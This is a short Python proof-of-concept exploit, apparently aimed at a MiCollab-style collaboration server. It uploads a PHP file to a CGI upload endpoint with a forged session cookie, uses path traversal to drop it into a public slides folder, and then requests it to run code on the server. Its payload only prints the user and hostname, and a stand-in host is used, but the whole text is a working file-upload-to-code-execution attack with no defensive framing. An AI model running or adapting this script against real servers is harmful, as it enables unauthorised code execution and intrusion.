import requests
host = "micollab.example"
body = '<?php echo get_current_user()."\\n".php_uname("n"); ?>'
requests.post(
    f"https://{host}/awcuser/cgi-bin/upload_new_docs",
    headers={"Cookie": "edial_vcs.login=exploit-session"},
    files={"file": ("../slides/p.php", body)},
    data={"file_name": "../slides/p.php"},
)
requests.get(f"https://{host}/awc/slides/p.php")
